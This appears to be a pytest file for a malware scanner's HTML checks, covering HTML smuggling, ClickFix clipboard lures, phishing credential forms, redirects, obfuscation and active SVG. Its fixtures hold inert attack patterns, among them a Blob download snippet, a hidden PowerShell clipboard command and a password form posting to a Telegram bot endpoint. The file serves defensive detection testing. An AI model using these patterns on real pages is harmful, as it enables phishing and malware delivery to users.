"""Model-level tests for HTM-001..009."""

from __future__ import annotations

import base64

from tests.checks.scr._wp4 import check_outcome, child, text_ctx

from malscope.checks.htm import (
    htm_001_html_smuggling as h1,
)
from malscope.checks.htm import (
    htm_002_payload_decode as h2,
)
from malscope.checks.htm import (
    htm_003_clickfix as h3,
)
from malscope.checks.htm import (
    htm_004_credential_form as h4,
)
from malscope.checks.htm import (
    htm_005_target_email as h5,
)
from malscope.checks.htm import (
    htm_006_auto_redirect as h6,
)
from malscope.checks.htm import (
    htm_007_page_obfuscation as h7,
)
from malscope.checks.htm import (
    htm_008_svg_active_content as h8,
)
from malscope.checks.htm import (
    htm_009_executable_link as h9,
)
from malscope.core.enums import Severity as Sev
from malscope.core.filetypes import FileType as T
from malscope.core.modelkeys import HTML
from malscope.core.parsed import HtmlModel

ZIP_B64 = base64.b64encode(b"PK\x03\x04" + b"MALSCOPE-TEST-PAYLOAD" * 600).decode()
TXT_B64 = base64.b64encode(b"MALSCOPE-TEST-PAYLOAD " * 600).decode()
SMUG = (
    f'var d = atob("{ZIP_B64}"); var b = new Blob([d]); '
    'a.href = URL.createObjectURL(b); a.download = "invoice.zip";'
)


def html(**kw):  # type: ignore[no-untyped-def]
    base = dict(
        title=None,
        scripts=(),
        forms=(),
        meta_refresh=(),
        links=(),
        event_handlers=(),
        large_literals=(),
    )
    base.update(kw)
    return HtmlModel(**base)  # type: ignore[arg-type]


def test_htm001() -> None:
    check_outcome(h1.htm_html_smuggling, text_ctx(T.HTML, SMUG), Sev.HIGH)
    ctx = text_ctx(T.HTML, SMUG, children=(child(T.ZIP, decode=("base64",)),))
    check_outcome(h1.htm_html_smuggling, ctx, Sev.CRITICAL)
    check_outcome(
        h1.htm_html_smuggling, text_ctx(T.HTML, SMUG.replace("new Blob", "new Thing")), None
    )
    small = 'var b = new Blob(["x"]); a.download = "a.csv";'
    check_outcome(h1.htm_html_smuggling, text_ctx(T.HTML, small), None)


def test_htm002() -> None:
    check_outcome(h2.htm_payload_decode, text_ctx(T.HTML, f'var d="{ZIP_B64}";'), Sev.HIGH)
    check_outcome(h2.htm_payload_decode, text_ctx(T.HTML, f'var d="{TXT_B64}";'), Sev.MEDIUM)
    check_outcome(h2.htm_payload_decode, text_ctx(T.HTML, f'var d="{TXT_B64[:9000]}";'), None)


def test_htm003() -> None:
    cmd = 'navigator.clipboard.writeText("powershell -w h -c Write-Output malscope-test")'
    check_outcome(h3.htm_clickfix, text_ctx(T.HTML, cmd), Sev.CRITICAL)
    instr = "navigator.clipboard.writeText(code); <p>Press Windows + R then Ctrl + V</p>"
    check_outcome(h3.htm_clickfix, text_ctx(T.HTML, instr), Sev.HIGH)
    check_outcome(h3.htm_clickfix, text_ctx(T.HTML, 'navigator.clipboard.writeText("hello")'), None)


def test_htm004() -> None:
    page = (
        '<title>Microsoft 365</title><form action="https://collect.example.invalid/p">'
        '<input type="password"></form>'
    )
    model = html(title="Microsoft 365", forms=(("https://collect.example.invalid/p", True),))
    check_outcome(h4.htm_credential_form, text_ctx(T.HTML, page, extra={HTML: model}), Sev.MEDIUM)
    logo = page + '<img src="https://cdn.example.invalid/logo.png">'
    check_outcome(h4.htm_credential_form, text_ctx(T.HTML, logo, extra={HTML: model}), Sev.HIGH)
    tg = (
        '<input type="password"><script>fetch("https://api.telegram.org/botX/sendMessage")</script>'
    )
    check_outcome(
        h4.htm_credential_form,
        text_ctx(T.HTML, tg, extra={HTML: html(forms=((None, True),))}),
        Sev.HIGH,
    )
    local = '<form action="/login"><input type="password"></form>'
    check_outcome(
        h4.htm_credential_form,
        text_ctx(T.HTML, local, extra={HTML: html(forms=(("/login", True),))}),
        None,
    )


def test_htm005_masks_email() -> None:
    enc = base64.b64encode(b"victim@example.invalid").decode()
    out = check_outcome(
        h5.htm_target_email,
        text_ctx(T.HTML, f'<a href="https://x.example.invalid/#{enc}">'),
        Sev.MEDIUM,
    )
    assert all("victim@" not in e.value for e in out.drafts[0].evidence)
    check_outcome(
        h5.htm_target_email, text_ctx(T.HTML, 'f.value = "victim@example.invalid";'), Sev.MEDIUM
    )
    check_outcome(
        h5.htm_target_email, text_ctx(T.HTML, '<a href="https://x.example.invalid/a">'), None
    )


def test_htm006() -> None:
    check_outcome(
        h6.htm_auto_redirect,
        text_ctx(T.HTML, 'window.location = "https://x.example.invalid/"'),
        Sev.LOW,
    )
    check_outcome(
        h6.htm_auto_redirect,
        text_ctx(T.HTML, 'window.location = "https://abc.trycloudflare.com/"'),
        Sev.MEDIUM,
    )
    check_outcome(
        h6.htm_auto_redirect,
        text_ctx(T.HTML, 'location.replace("http://203.0.113.5/p")'),
        Sev.MEDIUM,
    )
    check_outcome(h6.htm_auto_redirect, text_ctx(T.HTML, "<p>hello</p>"), None)


def test_htm007() -> None:
    check_outcome(h7.htm_page_obfuscation, text_ctx(T.HTML, "eval(atob(x))"), Sev.LOW)
    check_outcome(
        h7.htm_page_obfuscation,
        text_ctx(T.HTML, "eval(atob(x)); if (e.keyCode == 123) {}"),
        Sev.MEDIUM,
    )
    check_outcome(h7.htm_page_obfuscation, text_ctx(T.HTML, "debugger; debugger;"), None)
    check_outcome(
        h7.htm_page_obfuscation, text_ctx(T.HTML, "debugger; debugger; debugger;"), Sev.LOW
    )


def test_htm008() -> None:
    svg = "<svg onload=\"window.location='https://x.example.invalid'\"></svg>"
    check_outcome(h8.htm_svg_active_content, text_ctx(T.SVG, svg), Sev.HIGH)  # root artifact
    check_outcome(
        h8.htm_svg_active_content,
        text_ctx(T.SVG, "<svg><script>var a=1</script></svg>"),
        Sev.MEDIUM,
    )
    check_outcome(h8.htm_svg_active_content, text_ctx(T.SVG, "<svg><rect/></svg>"), None)


def test_htm009() -> None:
    m = html(
        nav_links=(
            ("a", "https://dl.example.invalid/setup.exe?x=1", False),
            ("a", "https://ok.example.invalid/a.pdf", False),
        )
    )
    check_outcome(h9.htm_executable_link, text_ctx(T.HTML, "", extra={HTML: m}), Sev.MEDIUM)
    check_outcome(
        h9.htm_executable_link,
        text_ctx(T.HTML, "", extra={HTML: html(nav_links=(("a", "/local/setup.exe", False),))}),
        None,
    )
